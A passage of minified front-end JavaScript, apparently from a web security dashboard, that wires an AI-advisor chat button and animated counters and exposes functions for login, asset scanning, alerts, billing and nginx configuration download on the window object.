.ai-advisor-fab');p||(p=document.querySelector('button[aria-label*="安全顾问" i], button[aria-label*="AI" i]')),p?p.click():typeof toggleAiChat=="function"?toggleAiChat():typeof openAiAdvisor=="function"&&openAiAdvisor()}});function v(){document.querySelectorAll(".counter[data-count]").forEach(function(p){let h=parseInt(p.getAttribute("data-count"),10),m=p.getAttribute("data-suffix")||"",f=1200,y=0,b=null;function k(x){b||(b=x);let z=Math.min((x-b)/f,1),C=1-Math.pow(1-z,3),R=Math.floor(y+(h-y)*C);p.textContent=R+m,z<1&&requestAnimationFrame(k)}requestAnimationFrame(k)})}document.querySelector(".counter[data-count]")&&setTimeout(v,300),window.navigateTo=Dt,window.toggleAIChat=Vl,window.sendAIMessage=Mr,window.askAIQuick=Ql,window.analyzeFixer=id,window.loadSampleConfig=ed,window.clearFixer=td,window.doLogin=Cn,window.doRegister=Jt,window.doLogout=Lr,window.refreshAuthChallenge=Ml,window.copyApiToken=Rl,window.doResetPassword=Pl,window.toggleAuthForm=Ir,window.showProfileTab=cd,window.markAllAlertsRead=hd,window.toggleSetting=pd,window.saveNotificationSettings=bd,window.toggleApiKeyVisibility=yd,window.saveAIConfig=ud,window.clearAIConfig=fd,window.loadCreditsUsage=Zi,window.updateUserCredits=Ne,window.scanAsset=Xl,window.extractError=vt,window.friendlyError=sn,window.showToast=ne,window.isLoggedIn=$e,window.toggleAISetting=gd,window.editAsset=Wl,window.deleteAsset=Zl,window.createMonitor=Nl,window.aiSend=Or,window.aiAsk=Ar,window.createTeam=ql,window.markAlertRead=vd,window.loadEvolution=xi;try{nl()}catch(d){console.warn("initBillingPage error:",d)}document.body.addEventListener("click",function(d){d.target.closest('[data-action="add-asset"]')&&(d.preventDefault(),Uo())})});typeof window<"u"&&(window.downloadNginxConf=ad,window.downloadRepairReport=od);typeof window<"u"&&(window.copyText=ld,window.submitFindingFeedback=Hl);
